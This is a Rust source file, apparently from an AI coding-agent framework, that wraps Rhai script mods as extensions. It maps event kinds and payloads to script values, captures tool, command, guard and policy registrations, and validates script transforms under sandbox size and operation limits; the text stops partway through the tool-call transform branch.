//! `RhaiMod` — a script mod as an [`Extension`].
//!
//! Construction = compile + run the top-level script once against an
//! `Engine` whose natives capture `on` / `on_event` / `register_tool` /
//! `register_command` registrations into a shared cell;
//! [`RhaiMod::configure`] then replays the
//! captured registrations against the runner's `ExtensionApi`. The `Engine`
//! and the compiled `AST` are shared (via `Arc`) with the emitted
//! `ScriptHandler` / `ScriptToolDefinition` / `ScriptCommandDefinition`
//! adapters — every later `FnPtr` call goes through
//! [`FnPtr::call(&Engine, &AST, args)`](rhai::FnPtr::call), so closures stay
//! resolvable after the load-time script run completes.
//!
//! Event payloads are hand-mapped to Rhai object maps (the plan's
//! `#{content, success, is_error, canonical}` flattening for `ToolResult`
//! included);
//! `serde_json::Value` fields (`ToolCall.input`, provider `messages`) go
//! through `rhai::serde::to_dynamic` / `from_dynamic`.
//!
//! Known limitations (by design, not accident): callbacks are synchronous
//! `FnPtr` calls run inline inside the async adapter methods — no await
//! points, and no wall-clock timeout for ordinary emits (only the
//! hot-path events carry a dispatch budget, in `callback_bridge`); the
//! engine registers no fs/net/process natives, so a script mod cannot do
//! I/O — absence is the sandbox. `on_event` is the general-agent-aligned subset
//! (Emit/Serial kinds; a waterfall kind fails the mod's load at capture —
//! its transforms stay on `on()`, its deny floor on `register_guard`);
//! around-dispatch and `Ask` have no script form at all (async / UI
//! decision channel, and no `ask()` control value exists); scripts see
//! no registration scopes — `on_event` always registers Global (no
//! `on_event_scoped`).

use std::sync::{Arc, Mutex};

use async_trait::async_trait;
use codesmith_agent::extension::{
    AgentStartEvent, DispatchMode, Extension, ExtensionApi, ExtensionContext, ExtensionError,
    ExtensionEvent, ExtensionEventKind, ExtensionMetadata, ExtensionMode, InputEvent,
    ProviderFailure, ProviderRequestErrorEvent, RetryPlan, SessionBeforeCompactEvent,
    ToolCallEvent, ToolResultEvent,
};
use codesmith_agent::provider::ProviderId;
use codesmith_tools::{ToolError, ToolResult};
use rhai::Dynamic;

use super::kv::ModKvStore;
use super::mod_manifest::DiscoveredMod;

/// Script-side operation budget per call (plan §三.4). Generous for hook
/// logic, instant-death for runaway loops.
pub(crate) const MAX_OPERATIONS: u64 = 200_000;

/// Entry cap for a `session-before-compact` `pinned_hints` transform —
/// the hints ride the serial chain, so a runaway script must not bloat it.
pub(crate) const MAX_PINNED_HINTS: usize = 16;
/// Script-side call depth cap.
pub(crate) const MAX_CALL_LEVELS: usize = 64;
/// String/array/map size caps — bound worst-case per-op allocations while
/// leaving room for prompt-scale payloads (input transforms).
pub(crate) const MAX_STRING_SIZE: usize = 8 * 1024 * 1024;
pub(crate) const MAX_ARRAY_SIZE: usize = 100_000;
pub(crate) const MAX_MAP_SIZE: usize = 100_000;

/// Shared per-mod script runtime: the `Engine` (post-construction every Rhai
/// API we use takes `&self`) + the compiled `AST` (anonymous closures live
/// in its function library, so it must outlive every `FnPtr` call).
pub(crate) struct ScriptRuntime {
    pub(crate) engine: Arc<rhai::Engine>,
    pub(crate) ast: Arc<rhai::AST>,
}

/// One registration captured from the load-time script run (`on` /
/// `register_tool` / `register_command`). Public for host-side
/// introspection (`/mods list` contribution counts).
#[derive(Clone)]
pub enum ScriptRegistration {
    Handler {
        kind: ExtensionEventKind,
        callback: rhai::FnPtr,
    },
    /// The mod declares a loop entry (`register_loop("main")`) — consumed
    /// by the `rhai` turn executor, never replayed at `configure` (there
    /// is no `ExtensionApi` surface for it; the executor reads it off the
    /// retained mod through [`ExtensionRunner::loop_mod`]).
    Loop {
        /// Name of the named top-level fn the executor calls per turn
        /// (`fn main() { ... }` — capability calls are global functions).
        entry: String,
    },
    /// A compaction strategy captured by the
    /// `register_compaction_strategy(name, spec)` native. Like [`ScriptRegistration::Loop`],
    /// consumed directly by the host's compaction engine, never replayed at
    /// `configure` — resolved off the retained mod through
    /// [`ExtensionRunner::compaction_strategy`](crate::ExtensionRunner::compaction_strategy).
    CompactionStrategy {
        /// Selection key — config `[compaction] strategy = "<name>"`.
        name: String,
        /// `|snapshot| -> bool` — the trigger decision (pure; the aggregate
        /// snapshot is host-built, token counts precomputed).
        trigger: rhai::FnPtr,
        /// `|snapshot| -> #{keep_recent_rounds | keep_recent_tokens,
        /// summary_instructions?, summary_max_tokens?}` — the boundary and
        /// summary directives (pure data out; interpreted and invariant-
        /// checked by the host, see `codesmith_agent_runtime::compaction::
        /// strategy`).
        plan: rhai::FnPtr,
    },
    /// A micro-compaction sweep rule captured by the
    /// `register_sweep_rule(name, spec)` native — the "sweep before move"
    /// layer's eligibility *code*. The `eligible` closure (compiled at
    /// load) decides which old tool results a pass may clear and the rule's
    /// replacement parameters; the host owns the clearing primitive
    /// (replacement execution, byte accounting, idempotence, pairing —
    /// see `codesmith_agent_runtime::compaction::micro_compact`).
    SweepRule {
        name: String,
        /// `|view| -> bool` — pure eligibility over a host-built result
        /// view (`#{tool, is_error, has_media, content_chars,
        /// content_head, in_live_round}`).
        eligible: rhai::FnPtr,
        /// What a swept result collapses to (around any kept head/tail).
        placeholder: String,
        keep_head_chars: usize,
        keep_tail_chars: usize,
    },
    Tool {
        name: String,
        description: String,
        schema: serde_json::Value,
        callback: rhai::FnPtr,
    },
    /// A registered-tool replacement captured by the `replace_tool(spec, cb)`
    /// native (general-agent pattern d — wrap/delegate the incumbent). Replayed at
    /// `configure` via `ExtensionApi::replace_tool`; the host adapter
    /// preserves the incumbent's safety metadata (capabilities/approval
    /// ladder) and resolves `delegate()` against the incumbent it captured.
    ReplaceTool {
        /// Registered tool whose execution is taken over.
        name: String,
        /// Optional description override (model-visible catalog changes).
        description: Option<String>,
        /// Optional object-rooted input-schema override.
        schema: Option<serde_json::Value>,
        callback: rhai::FnPtr,
    },
    Command {
        name: String,
        description: String,
        callback: rhai::FnPtr,
    },
    /// Route B — a named system-prompt section captured by the
    /// `register_prompt_section(id, text)` native. Replayed at
    /// `configure` via `ExtensionApi::register_prompt_section`.
    PromptSection { id: String, text: String },
    /// Route B — a mod-contributed skill captured by the
    /// `register_skill(spec)` native. Replayed at `configure` via
    /// `ExtensionApi::register_skill` (owner baked to the mod id).
    Skill {
        name: String,
        description: String,
        body: String,
        when_to_use: Option<String>,
    },
    /// Route A — a declarative provider alias captured by the
    /// `register_provider(spec)` native. Replayed at `configure` via
    /// `ExtensionApi::register_provider_alias`.
    Provider {
        id: String,
        target: ProviderId,
        base_url: Option<String>,
        default_model: Option<String>,
        http_headers: Option<std::collections::HashMap<String, String>>,
    },
    /// A session-log fold captured by the `register_message_projection(key,
    /// init, fold)` native. Replayed at `configure` via
    /// `ExtensionApi::register_message_projection` (the closure adapter
    /// converts JSON state / `Message` ↔ Rhai `Dynamic`).
    MessageProjection {
        key: String,
        init: serde_json::Value,
        fold: rhai::FnPtr,
    },
    /// A deny-only tool guard captured by the `register_guard(callback)`
    /// native. Replayed at `configure` via `ExtensionApi::on_variant` with a
    /// `codesmith_agent::extension::GuardHandler` (label baked to the mod
    /// id; a returned string denies, anything else abstains).
    Guard { callback: rhai::FnPtr },
    /// A data policy captured by the `register_policy(kind, config_map)`
    /// native. Replayed at `configure` via `ExtensionApi::register_policy`;
    /// last-wins by load order (a user mod overrides a builtin).
    Policy {
        kind: codesmith_agent::policy::PolicyKind,
        config: serde_json::Value,
    },
    /// A builtin-command disable captured by the `disable_command(name)`
    /// native. Replayed at `configure` via `ExtensionApi::disable_command`;
    /// cleared with the generation's other bound registrations (a
    /// disabled-then-unloaded mod stops disabling).
    DisableCommand { name: String },
}

type RegistrationCell = Arc<Mutex<Vec<ScriptRegistration>>>;

// === Event-name mapping (32 kinds, kebab-case) =============================

/// Parse a script-side event name (kebab-case) into its
/// [`ExtensionEventKind`]. `None` for unknown names (surfaced as a script
/// error at registration time).
pub(crate) fn event_kind_from_name(name: &str) -> Option<ExtensionEventKind> {
    Some(match name {
        "project-trust" => ExtensionEventKind::ProjectTrust,
        "session-start" => ExtensionEventKind::SessionStart,
        "input" => ExtensionEventKind::Input,
        "before-agent-start" => ExtensionEventKind::BeforeAgentStart,
        "agent-start" => ExtensionEventKind::AgentStart,
        "turn-start" => ExtensionEventKind::TurnStart,
        "before-provider-headers" => ExtensionEventKind::BeforeProviderHeaders,
        "before-provider-request" => ExtensionEventKind::BeforeProviderRequest,
        "after-provider-response" => ExtensionEventKind::AfterProviderResponse,
        "provider-request-error" => ExtensionEventKind::ProviderRequestError,
        "turn-stopping" => ExtensionEventKind::TurnStopping,
        "tool-execution-start" => ExtensionEventKind::ToolExecutionStart,
        "assistant-stream" => ExtensionEventKind::AssistantStream,
        "tool-call" => ExtensionEventKind::ToolCall,
        "tool-execution-update" => ExtensionEventKind::ToolExecutionUpdate,
        "tool-result" => ExtensionEventKind::ToolResult,
        "tool-execution-end" => ExtensionEventKind::ToolExecutionEnd,
        "turn-end" => ExtensionEventKind::TurnEnd,
        "agent-end" => ExtensionEventKind::AgentEnd,
        "agent-settled" => ExtensionEventKind::AgentSettled,
        "session-before-switch" => ExtensionEventKind::SessionBeforeSwitch,
        "session-before-fork" => ExtensionEventKind::SessionBeforeFork,
        "session-shutdown" => ExtensionEventKind::SessionShutdown,
        "session-before-compact" => ExtensionEventKind::SessionBeforeCompact,
        "session-compact" => ExtensionEventKind::SessionCompact,
        "result-verified" => ExtensionEventKind::ResultVerified,
        "tools-change" => ExtensionEventKind::ToolsChange,
        "workflow-start" => ExtensionEventKind::WorkflowStart,
        "workflow-log" => ExtensionEventKind::WorkflowLog,
        "workflow-agent-start" => ExtensionEventKind::WorkflowAgentStart,
        "workflow-agent-end" => ExtensionEventKind::WorkflowAgentEnd,
        "workflow-end" => ExtensionEventKind::WorkflowEnd,
        _ => return None,
    })
}

/// The kebab-case script-side name for a kind (the inverse of
/// [`event_kind_from_name`]); used to stamp a `kind` field on payloads.
pub(crate) fn event_name_from_kind(kind: ExtensionEventKind) -> &'static str {
    match kind {
        ExtensionEventKind::AssistantStream => "assistant-stream",
        ExtensionEventKind::ProjectTrust => "project-trust",
        ExtensionEventKind::SessionStart => "session-start",
        ExtensionEventKind::Input => "input",
        ExtensionEventKind::BeforeAgentStart => "before-agent-start",
        ExtensionEventKind::AgentStart => "agent-start",
        ExtensionEventKind::TurnStart => "turn-start",
        ExtensionEventKind::BeforeProviderHeaders => "before-provider-headers",
        ExtensionEventKind::BeforeProviderRequest => "before-provider-request",
        ExtensionEventKind::AfterProviderResponse => "after-provider-response",
        ExtensionEventKind::ProviderRequestError => "provider-request-error",
        ExtensionEventKind::TurnStopping => "turn-stopping",
        ExtensionEventKind::ToolExecutionStart => "tool-execution-start",
        ExtensionEventKind::ToolCall => "tool-call",
        ExtensionEventKind::ToolExecutionUpdate => "tool-execution-update",
        ExtensionEventKind::ToolResult => "tool-result",
        ExtensionEventKind::ToolExecutionEnd => "tool-execution-end",
        ExtensionEventKind::TurnEnd => "turn-end",
        ExtensionEventKind::AgentEnd => "agent-end",
        ExtensionEventKind::AgentSettled => "agent-settled",
        ExtensionEventKind::SessionBeforeSwitch => "session-before-switch",
        ExtensionEventKind::SessionBeforeFork => "session-before-fork",
        ExtensionEventKind::SessionShutdown => "session-shutdown",
        ExtensionEventKind::SessionBeforeCompact => "session-before-compact",
        ExtensionEventKind::SessionCompact => "session-compact",
        ExtensionEventKind::ResultVerified => "result-verified",
        ExtensionEventKind::ToolsChange => "tools-change",
        ExtensionEventKind::WorkflowStart => "workflow-start",
        ExtensionEventKind::WorkflowLog => "workflow-log",
        ExtensionEventKind::WorkflowAgentStart => "workflow-agent-start",
        ExtensionEventKind::WorkflowAgentEnd => "workflow-agent-end",
        ExtensionEventKind::WorkflowEnd => "workflow-end",
        // `ExtensionEventKind` is `#[non_exhaustive]`; the wildcard is
        // unreachable while this crate tracks every variant (the 32-entry
        // round-trip test guards that).
        _ => "unknown-event",
    }
}

// === Event payload mapping ==================================================

fn session_reason(r: codesmith_agent::extension::SessionReason) -> &'static str {
    match r {
        codesmith_agent::extension::SessionReason::Startup => "startup",
        codesmith_agent::extension::SessionReason::Reload => "reload",
        codesmith_agent::extension::SessionReason::New => "new",
        codesmith_agent::extension::SessionReason::Resume => "resume",
        codesmith_agent::extension::SessionReason::Fork => "fork",
    }
}

fn turn_end_reason(r: codesmith_agent::extension::TurnEndReason) -> &'static str {
    match r {
        codesmith_agent::extension::TurnEndReason::NoToolCalls => "no-tool-calls",
        codesmith_agent::extension::TurnEndReason::MaxSteps => "max-steps",
        codesmith_agent::extension::TurnEndReason::Interrupted => "interrupted",
        codesmith_agent::extension::TurnEndReason::Error => "error",
    }
}

fn trust_reason(r: codesmith_agent::extension::TrustReason) -> &'static str {
    match r {
        codesmith_agent::extension::TrustReason::FirstLoad => "first-load",
        codesmith_agent::extension::TrustReason::Trusted => "trusted",
        codesmith_agent::extension::TrustReason::Untrusted => "untrusted",
    }
}

fn mode_string(m: ExtensionMode) -> &'static str {
    match m {
        // The retired TUI's name is the compatibility value for the
        // interactive REPL: mods already compare `ctx.mode == "tui"`.
        ExtensionMode::Interactive => "tui",
        ExtensionMode::Rpc => "rpc",
        ExtensionMode::Json => "json",
        ExtensionMode::Print => "print",
    }
}

/// Build a Rhai object map from `(key, value)` entries.
fn dynamic_map(entries: Vec<(&str, Dynamic)>) -> Dynamic {
    let mut m = rhai::Map::new();
    for (k, v) in entries {
        m.insert(k.into(), v);
    }
    Dynamic::from(m)
}

/// `serde_json::Value` → Rhai dynamic (`rhai::serde::to_dynamic`); `UNIT`
/// on conversion failure (defensive — all `Value`s convert).
pub(crate) fn json_to_dynamic(value: &serde_json::Value) -> Dynamic {
    rhai::serde::to_dynamic(value).unwrap_or(Dynamic::UNIT)
}

/// Rhai dynamic → `serde_json::Value` (`rhai::serde::from_dynamic`).
pub(crate) fn dynamic_to_json(value: &Dynamic) -> Result<serde_json::Value, String> {
    rhai::serde::from_dynamic::<serde_json::Value>(value)
        .map_err(|e| format!("convert Rhai value to JSON: {e}"))
}

/// The handler-side context map: `#{cwd, mode, idle, generation, agent}`.
/// `agent` is `#{main, type}` — the dispatch's agent identity (`type` is
/// `()` on the main turn), so a callback can tell a sub-agent turn from
/// the main turn.
pub(crate) fn ctx_to_dynamic(ctx: &dyn ExtensionContext) -> Dynamic {
    let identity = ctx.agent_identity();
    dynamic_map(vec![
        ("cwd", Dynamic::from(ctx.cwd().display().to_string())),
        ("mode", Dynamic::from(mode_string(ctx.mode()))),
        ("idle", Dynamic::from(ctx.is_idle())),
        ("generation", Dynamic::from(ctx.generation() as i64)),
        (
            "agent",
            dynamic_map(vec![
                ("main", Dynamic::from(identity.is_main())),
                (
                    "type",
                    identity
                        .agent_type
                        .map(Dynamic::from)
                        .unwrap_or(Dynamic::UNIT),
                ),
            ]),
        ),
    ])
}

/// Convert an event into the script-side payload map. Every payload carries
/// a `kind` field (the kebab-case event name) plus its variant fields;
/// `ToolResult` flattens to `#{content, success, is_error, canonical}`
/// (`canonical` is `()` when the tool produced none).
pub(crate) fn event_to_dynamic(event: &ExtensionEvent) -> Dynamic {
    let kind = event_name_from_kind(event.kind());
    let mut entries: Vec<(&str, Dynamic)> = match event {
        ExtensionEvent::ProjectTrust { reason } => {
            vec![("reason", Dynamic::from(trust_reason(*reason)))]
        }
        ExtensionEvent::SessionStart { reason } => {
            vec![("reason", Dynamic::from(session_reason(*reason)))]
        }
        ExtensionEvent::Input(e) => vec![("text", Dynamic::from(e.text.clone()))],
        ExtensionEvent::AssistantStream(e) => {
            vec![("text", Dynamic::from(e.text.clone()))]
        }
        ExtensionEvent::BeforeAgentStart(e) => vec![
            (
                "system_prompt",
                e.system_prompt
                    .clone()
                    .map(Dynamic::from)
                    .unwrap_or(Dynamic::UNIT),
            ),
            (
                "inject_message",
                e.inject_message
                    .clone()
                    .map(Dynamic::from)
                    .unwrap_or(Dynamic::UNIT),
            ),
        ],
        ExtensionEvent::AgentStart => vec![],
        ExtensionEvent::TurnStart { turn_id } => {
            vec![("turn_id", Dynamic::from(turn_id.clone()))]
        }
        ExtensionEvent::BeforeProviderHeaders(e) => {
            vec![("headers", json_to_dynamic(&e.headers))]
        }
        ExtensionEvent::BeforeProviderRequest(e) => {
            vec![("messages", json_to_dynamic(&e.messages))]
        }
        ExtensionEvent::AfterProviderResponse(e) => {
            vec![("response", json_to_dynamic(&e.response))]
        }
        ExtensionEvent::ProviderRequestError(e) => vec![
            (
                "failure",
                dynamic_map(vec![
                    ("category", Dynamic::from(e.failure.category.clone())),
                    ("message", Dynamic::from(e.failure.message.clone())),
                ]),
            ),
            ("attempt", Dynamic::from(i64::from(e.attempt))),
            (
                "plan",
                match &e.plan {
                    RetryPlan::Retry { delay_ms } => dynamic_map(vec![
                        ("action", Dynamic::from("retry")),
                        (
                            "delay_ms",
                            Dynamic::from(i64::try_from(*delay_ms).unwrap_or(i64::MAX)),
                        ),
                    ]),
                    RetryPlan::GiveUp => dynamic_map(vec![("action", Dynamic::from("give-up"))]),
                },
            ),
        ],
        ExtensionEvent::TurnStopping(e) => {
            vec![("reason", Dynamic::from(turn_end_reason(e.reason)))]
        }
        ExtensionEvent::ToolExecutionStart => vec![],
        ExtensionEvent::ToolCall(e) => vec![
            ("id", Dynamic::from(e.id.clone())),
            ("name", Dynamic::from(e.name.clone())),
            ("input", json_to_dynamic(&e.input)),
        ],
        ExtensionEvent::ToolExecutionUpdate(e) => vec![
            ("id", Dynamic::from(e.id.clone())),
            ("name", Dynamic::from(e.name.clone())),
            ("message", Dynamic::from(e.message.clone())),
        ],
        ExtensionEvent::ToolResult(e) => {
            // Flatten `Result<ToolResult, ToolError>` →
            // `#{content, success, is_error, canonical}`. `canonical` is the
            // structured machine value (`()` when the tool produced none).
            let (content, success, is_error, canonical) = match &e.result {
                Ok(r) => (
                    r.content.clone(),
                    r.success,
                    false,
                    r.canonical
                        .as_deref()
                        .map(json_to_dynamic)
                        .unwrap_or(Dynamic::UNIT),
                ),
                Err(err) => (err.to_string(), false, true, Dynamic::UNIT),
            };
            vec![
                ("content", Dynamic::from(content)),
                ("success", Dynamic::from(success)),
                ("is_error", Dynamic::from(is_error)),
                ("canonical", canonical),
                ("id", Dynamic::from(e.id.clone())),
                ("name", Dynamic::from(e.name.clone())),
            ]
        }
        ExtensionEvent::ToolExecutionEnd => vec![],
        ExtensionEvent::TurnEnd {
            turn_id,
            reason,
            steps,
            tool_calls,
            usage,
        } => vec![
            ("turn_id", Dynamic::from(turn_id.clone())),
            ("reason", Dynamic::from(turn_end_reason(*reason))),
            ("steps", Dynamic::from(i64::from(*steps))),
            ("tool_calls", Dynamic::from(i64::from(*tool_calls))),
            (
                "usage",
                dynamic_map(vec![
                    ("input_tokens", Dynamic::from(i64::from(usage.input_tokens))),
                    (
                        "output_tokens",
                        Dynamic::from(i64::from(usage.output_tokens)),
                    ),
                ]),
            ),
        ],
        ExtensionEvent::AgentEnd => vec![],
        ExtensionEvent::AgentSettled => vec![],
        ExtensionEvent::SessionBeforeSwitch => vec![],
        ExtensionEvent::SessionBeforeFork => vec![],
        ExtensionEvent::SessionShutdown => vec![],
        ExtensionEvent::SessionBeforeCompact(e) => vec![
            (
                "current_tokens",
                Dynamic::from(i64::try_from(e.current_tokens).unwrap_or(i64::MAX)),
            ),
            (
                "threshold",
                Dynamic::from(i64::try_from(e.threshold).unwrap_or(i64::MAX)),
            ),
            (
                "pinned_hints",
                Dynamic::from(
                    e.pinned_hints
                        .iter()
                        .cloned()
                        .map(Dynamic::from)
                        .collect::<Vec<_>>(),
                ),
            ),
        ],
        ExtensionEvent::SessionCompact(e) => vec![
            ("summary", Dynamic::from(e.summary.clone())),
            (
                "kept_messages",
                Dynamic::from(i64::try_from(e.kept_messages).unwrap_or(i64::MAX)),
            ),
        ],
        ExtensionEvent::ResultVerified(e) => vec![
            ("verdict", Dynamic::from(e.verdict.clone())),
            ("claim", Dynamic::from(e.claim.clone())),
            (
                "command",
                e.command
                    .clone()
                    .map(Dynamic::from)
                    .unwrap_or(Dynamic::UNIT),
            ),
            (
                "exit_code",
                e.exit_code.map(Dynamic::from).unwrap_or(Dynamic::UNIT),
            ),
        ],
        ExtensionEvent::ToolsChange { added, removed } => vec![
            (
                "added",
                Dynamic::from(added.iter().cloned().map(Dynamic::from).collect::<Vec<_>>()),
            ),
            (
                "removed",
                Dynamic::from(
                    removed
                        .iter()
                        .cloned()
                        .map(Dynamic::from)
                        .collect::<Vec<_>>(),
                ),
            ),
        ],
        ExtensionEvent::WorkflowStart => vec![],
        ExtensionEvent::WorkflowLog(e) => {
            vec![("message", Dynamic::from(e.message.clone()))]
        }
        ExtensionEvent::WorkflowAgentStart(e) => {
            vec![("objective", Dynamic::from(e.objective.clone()))]
        }
        ExtensionEvent::WorkflowAgentEnd(e) => vec![
            ("status", Dynamic::from(e.status.clone())),
            ("steps", Dynamic::from(i64::from(e.steps))),
        ],
        ExtensionEvent::WorkflowEnd(e) => vec![
            ("status", Dynamic::from(e.status.clone())),
            (
                "error",
                e.error.clone().map(Dynamic::from).unwrap_or(Dynamic::UNIT),
            ),
            ("agent_calls", Dynamic::from(i64::from(e.agent_calls))),
        ],
        // `ExtensionEvent` is `#[non_exhaustive]` — wildcard required; the
        // per-kind table (`event_payload_keys_cover_every_kind`) keeps the
        // explicit arms in lockstep.
        _ => vec![],
    };
    entries.insert(0, ("kind", Dynamic::from(kind)));
    dynamic_map(entries)
}

// === Control-value markers ==================================================

/// Reserved marker key. Scripts never read these maps — they only return
/// them — so the `$` prefix just keeps the key out of the author's namespace
/// conventions.
pub(crate) const CONTROL_KEY: &str = "$control";

fn control_value(control: &str, value: Dynamic) -> Dynamic {
    let mut m = rhai::Map::new();
    m.insert(CONTROL_KEY.into(), Dynamic::from(control.to_string()));
    m.insert("value".into(), value);
    Dynamic::from(m)
}

/// Extract `(control, value)` when `ret` is a control marker.
pub(crate) fn split_control(ret: &Dynamic) -> Option<(String, Dynamic)> {
    let map = ret.clone().try_cast::<rhai::Map>()?;
    let control = map
        .get(CONTROL_KEY)
        .and_then(|d| d.clone().try_cast::<String>())?;
    let value = map.get("value").cloned().unwrap_or(Dynamic::UNIT);
    Some((control, value))
}

// === Transform merging ======================================================

fn map_field_string(map: &rhai::Map, key: &str) -> Option<String> {
    map.get(key).and_then(|d| d.clone().try_cast::<String>())
}

fn map_field_bool(map: &rhai::Map, key: &str) -> Option<bool> {
    map.get(key).and_then(|d| d.clone().try_cast::<bool>())
}

/// Merge a `transform(#{...})` field map into the running event (plan §三.3:
/// "按事件种类合并可变字段后继续链"). Only the transform-capable kinds
/// have actionable fields; a transform at any other seam (or with no
/// recognized fields) degrades to `Continue`, mirroring the runner's
/// "越权 seam 忽略" semantics.
pub(crate) fn merge_transform(
    event: &ExtensionEvent,
    fields: &Dynamic,
) -> codesmith_agent::extension::HandlerOutcome {
    use codesmith_agent::extension::HandlerOutcome;
    let Some(map) = fields.clone().try_cast::<rhai::Map>() else {
        tracing::warn!(target: "codesmith_mods", "transform() argument must be an object map");
        return HandlerOutcome::Continue;
    };
    match event {
        ExtensionEvent::Input(_) => match map_field_string(&map, "text") {
            Some(text) => HandlerOutcome::Transform(ExtensionEvent::Input(InputEvent { text })),
            None => {
                tracing::warn!(target: "codesmith_mods", "input transform requires a string `text` field");
                HandlerOutcome::Continue
            }
        },
        ExtensionEvent::BeforeAgentStart(cur) => {
            let mut next = AgentStartEvent {
                system_prompt: cur.system_prompt.clone(),
                inject_message: cur.inject_message.clone(),
            };
            let mut changed = false;
            if let Some(d) = map.get("system_prompt") {
                // string → Some(value), unit `()` → None (explicit clear),
                // absent → keep. Any other type is a mod bug — warn and
                // keep, so a typo'd `system_prompt: 42` cannot silently
                // wipe the whole system prompt.
                if d.is_unit() {
                    next.system_prompt = None;
                    changed = true;
                } else if let Some(s) = d.clone().try_cast::<String>() {
                    next.system_prompt = Some(s);
                    changed = true;
                } else {
                    tracing::warn!(
                        target: "codesmith_mods",
                        "before-agent-start transform: system_prompt must be a string or () — ignored"
                    );
                }
            }
            if let Some(d) = map.get("inject_message") {
                // Same three-way contract as `system_prompt` above.
                if d.is_unit() {
                    next.inject_message = None;
                    changed = true;
                } else if let Some(s) = d.clone().try_cast::<String>() {
                    next.inject_message = Some(s);
                    changed = true;
                } else {
                    tracing::warn!(
                        target: "codesmith_mods",
                        "before-agent-start transform: inject_message must be a string or () — ignored"
                    );
                }
            }
            if changed {
                HandlerOutcome::Transform(ExtensionEvent::BeforeAgentStart(next))
            } else {
                tracing::warn!(target: "codesmith_mods", "before-agent-start transform recognized no fields (need system_prompt / inject_message)");
                HandlerOutcome::Continue
            }
        }
        ExtensionEvent::SessionBeforeCompact(cur) => {
            // `pinned_hints` is the writable field — chain-visible but v1
            // host-unconsumed (see the field doc): a transform writes what
            // later handlers in this serial chain read. Same three-way
            // contract as `inject_message`: array-of-strings = set, `()` =
            // clear, absent = keep; anything else warns and keeps.
            let Some(d) = map.get("pinned_hints") else {
                tracing::warn!(
                    target: "codesmith_mods",
                    "session-before-compact transform requires an array-of-strings `pinned_hints` field"
                );
                return HandlerOutcome::Continue;
            };
            let hints: Vec<String> = if d.is_unit() {
                Vec::new()
            } else {
                match d.clone().try_cast::<rhai::Array>() {
                    Some(items) => {
                        let mut hints = Vec::with_capacity(items.len());
                        for item in items {
                            match item.try_cast::<String>() {
                                Some(s) if hints.len() < MAX_PINNED_HINTS => hints.push(s),
                                Some(_) => {
                                    tracing::warn!(
                                        target: "codesmith_mods",
                                        "session-before-compact transform: pinned_hints exceeds \
                                         {MAX_PINNED_HINTS} entries — ignored"
                                    );
                                    return HandlerOutcome::Continue;
                                }
                                None => {
                                    tracing::warn!(
                                        target: "codesmith_mods",
                                        "session-before-compact transform: pinned_hints entries \
                                         must be strings — ignored"
                                    );
                                    return HandlerOutcome::Continue;
                                }
                            }
                        }
                        hints
                    }
                    None => {
                        tracing::warn!(
                            target: "codesmith_mods",
                            "session-before-compact transform: pinned_hints must be an array of \
                             strings — ignored"
                        );
                        return HandlerOutcome::Continue;
                    }
                }
            };
            HandlerOutcome::Transform(ExtensionEvent::SessionBeforeCompact(
                SessionBeforeCompactEvent {
                    current_tokens: cur.current_tokens,
                    threshold: cur.threshold,
                    pinned_hints: hints,
                },
            ))
        }
        ExtensionEvent::BeforeProviderRequest(_) => {
            if let Some(d) = map.get("messages") {
                match dynamic_to_json(d) {
                    // `messages` flows into provider serialization: require
                    // an array of role-bearing message maps so a wrong shape
                    // is rejected at this seam, not far downstream.
                    Ok(messages)
                        if messages.is_array()
                            && messages.as_array().is_some_and(|ms| {
                                ms.iter().all(|m| {
                                    m.is_object() && m.get("role").is_some_and(|r| r.is_string())
                                })
                            }) =>
                    {
                        HandlerOutcome::Transform(ExtensionEvent::BeforeProviderRequest(
                            codesmith_agent::extension::BeforeProviderRequestEvent { messages },
                        ))
                    }
                    Ok(_) => {
                        tracing::warn!(
                            target: "codesmith_mods",
                            "before-provider-request transform: `messages` must be an array of \
                             role-bearing message maps — ignored"
                        );
                        HandlerOutcome::Continue
                    }
                    Err(e) => {
                        tracing::warn!(target: "codesmith_mods", "provider-request transform: {e}");
                        HandlerOutcome::Continue
                    }
                }
            } else {
                tracing::warn!(target: "codesmith_mods", "before-provider-request transform requires a `messages` field");
                HandlerOutcome::Continue
            }
        }
        ExtensionEvent::ToolResult(cur) => {
            let (mut content, mut success, mut canonical, metadata) = match &cur.result {
                Ok(r) => (
                    r.content.clone(),
                    r.success,
                    r.canonical.clone(),
                    r.metadata.clone(),
                ),
                Err(err) => (err.to_string(), false, None, None),
            };
            let mut changed = false;
            let mut content_rewritten = false;
            if let Some(c) = map_field_string(&map, "content") {
                content = c;
                content_rewritten = true;
                changed = true;
            }
            if let Some(s) = map_field_bool(&map, "success") {
                success = s;
                changed = true;
            }
            // Canonical/rendered separation: rewriting the rendering leaves
            // the machine value untouched; only an explicit `canonical`
            // field replaces it. Metadata (host bookkeeping) carries
            // through, never rewritten from scripts.
            if let Some(d) = map.get("canonical") {
                match dynamic_to_json(d) {
                    Ok(value) => {
                        canonical = Some(std::sync::Arc::new(value));
                        changed = true;
                    }
                    Err(e) => {
                        tracing::warn!(target: "codesmith_mods", "tool-result transform: canonical: {e}");
                    }
                }
            }
            if !changed {
                tracing::warn!(target: "codesmith_mods", "tool-result transform recognized no fields (need content / success / canonical)");
                return HandlerOutcome::Continue;
            }
            // A transform that names neither flag keeps the lane the event
            // arrived in: `success: false` is the result's own state, not a
            // request to turn it into a dispatch error.
            let is_error = match (
                map_field_bool(&map, "is_error"),
                map_field_bool(&map, "success"),
            ) {
                (Some(v), _) => v,
                (None, Some(s)) => !s,
                (None, None) => cur.result.is_err(),
            };
            let result = if is_error {
                match &cur.result {
                    // No rewritten content: the original error stands,
                    // variant and all.
                    Err(err) if !content_rewritten => Err(err.clone()),
                    _ => Err(ToolError::execution_failed(content)),
                }
            } else {
                Ok(ToolResult {
                    content,
                    success,
                    canonical,
                    metadata,
                })
            };
            HandlerOutcome::Transform(ExtensionEvent::ToolResult(ToolResultEvent {
                id: cur.id.clone(),
                name: cur.name.clone(),
                result,
            }))
        }
        ExtensionEvent::ToolCall(cur) => {
            // Route B (pipeline refinement): the pre-execute rewrite —
            // `transform(#{ input: {...} })` replaces the call's input; the
            // host applies it before approval + execution.
            if let Some(d) = map.get("input") {
                match dynamic_to_json(d) {
                    // The rewritten input feeds tool execution: require an
                    // object map so a wrong shape is rejected at this seam.
                    Ok(input) if input.is_object() => {
                        HandlerOutcome::Transform(ExtensionEvent::ToolCall(ToolCallEvent {
                            id: cur.id.clone(),
                            name: cur.name.clone(),
                            input,
                        }))
                    }
                    Ok(_) => {
                        tracing::warn!(
                            target: "codesmith_mods",
                            "tool-call transform: `input` must be an object map — ignored"
                        );
                        HandlerOutcome::Continue
                    }
                    Err(e) => {
